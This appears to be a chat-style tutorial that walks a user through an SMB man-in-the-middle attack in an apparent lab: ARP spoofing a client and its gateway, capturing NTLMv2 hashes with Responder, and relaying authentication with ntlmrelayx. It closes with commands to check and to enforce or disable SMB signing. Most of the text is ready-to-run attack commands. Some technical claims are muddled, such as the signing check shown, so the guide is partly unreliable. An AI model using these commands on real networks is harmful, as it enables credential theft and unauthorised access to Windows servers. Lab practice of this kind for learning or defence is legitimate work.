# Capture NTLMv2 hashes

Based on your setup:  
- **Attacker (Kali)**: `192.168.150.198` (subnet `192.168.150.0/24`)  
- **SMB Server (Windows 2019)**: `192.168.35.10` (subnet `192.168.35.0/24`)  

**You can ARP spoof the client in the `150.0/24` subnet**, but **not the server (`35.0/24`)** directly. Here's how to MITM the traffic:

---

### **Attack Strategy**
Since the server is on a different subnet, you must:  
1. **Poison the client (`192.168.150.X`)** and **its gateway** in the `150.0/24` subnet.  
2. **Intercept client→server traffic** as it passes through your attacker machine.  

#### **Prerequisites**
- **Client IP**: Assume a client in `150.0/24` (e.g., `192.168.150.100`).  
- **Gateway IP**: The router connecting `150.0/24` to `35.0/24` (e.g., `192.168.150.1`).  

---

### **Step-by-Step Attack**  
#### 1. **Enable IP Forwarding** (on Kali)  
```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```

#### 2. **ARP Spoof the Client & Gateway**  
- **Poison the client's ARP cache**:  
  ```bash
  arpspoof -i eth0 -t 192.168.150.100 192.168.150.1
  ```  
  *(Makes the client believe you are the gateway)*  

- **Poison the gateway's ARP cache**:  
  ```bash
  arpspoof -i eth0 -t 192.168.150.1 192.168.150.100
  ```  
  *(Makes the gateway believe you are the client)*  

#### 3. **Intercept SMB Traffic**  
Use `responder` or `ntlmrelayx` to capture/relay SMB authentication:  
```bash
# Capture NTLMv2 hashes
responder -I eth0 -wv

# OR: Relay SMB auth to another target (e.g., another server in 35.0/24)
ntlmrelayx.py -t smb://192.168.35.20 -smb2support
```

#### 4. **Trigger SMB Traffic**  
On the client (`192.168.150.100`), access the SMB server:  
```powershell
net use \\192.168.35.10\ShareName
```

---

### **Scenarios & Results**  
#### 🔓 **Scenario 1: SMB Signing NOT Required**  
- **Result**:  
  - `responder` captures NTLMv2 hashes.  
  - `ntlmrelayx` successfully relays SMB sessions to `192.168.35.20`.  
- **Why?**: Unsigned packets allow credential theft/relay.  

#### 🔐 **Scenario 2: SMB Signing REQUIRED**  
- **Result**:  
  - `ntlmrelayx` fails with:  
    ```plaintext
    [-] Signing is required, attack not possible!
    ```  
  - `responder` captures hashes but cannot relay sessions.  
- **Why?**: Server rejects unsigned packets.  

---

### **Verification**  
#### Check SMB Signing Status (From Client)  
```powershell
Get-SmbConnection -ServerName 192.168.35.10 | 
  Select-Object ServerName, Dialect, SigningEnabled
```  
- `SigningEnabled: True` = Protected (Scenario 2).  
- `SigningEnabled: False` = Vulnerable (Scenario 1).  

---

### **Key Notes**  
1. **You only control the client's subnet**:  
   - Traffic between the gateway and server (`35.0/24`) is **not** intercepted.  
   - Attacks rely on manipulating **client-side traffic**.  

2. **Critical Dependencies**:  
   - The client must be in the **same subnet** as your attacker (`150.0/24`).  
   - The gateway must **not block ARP spoofing** (common in local labs).  

3. **What You Can Achieve**:  
   - Steal credentials via `responder`.  
   - Relay SMB sessions to **other servers in `35.0/24`** (if signing disabled).  
   - **Cannot relay to the original server** (`192.168.35.10`) due to SMB session conflicts.  

---

### **Fix SMB Signing on Windows Server**  
Enforce signing (Scenario 2):  
```powershell
Set-SmbServerConfiguration -RequireSecuritySignature $true -Confirm:$false
```  
Disable it (Scenario 1):  
```powershell
Set-SmbServerConfiguration -RequireSecuritySignature $false -Confirm:$false
```

By following this approach, you'll successfully simulate SMB attacks across subnets! 🔥
